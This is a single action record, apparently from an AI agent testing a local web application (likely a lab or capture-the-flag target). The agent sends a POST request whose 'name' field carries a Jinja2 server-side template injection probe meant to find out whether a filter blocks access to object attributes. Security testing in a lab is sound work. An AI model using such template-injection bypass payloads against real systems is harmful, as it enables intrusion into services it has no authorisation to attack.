# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 302表示namespace属性可通过过滤器链安全读取，500表示被拦截","directly_call_identifier":"test_namespace_attr_filter_read","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={% if namespace|attr('__dict__') %}{{1}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"identifier":"test_ns_attr_filter","next_movements":[{"id":"try_namespace_or_filters","op":"doing"}]}
```

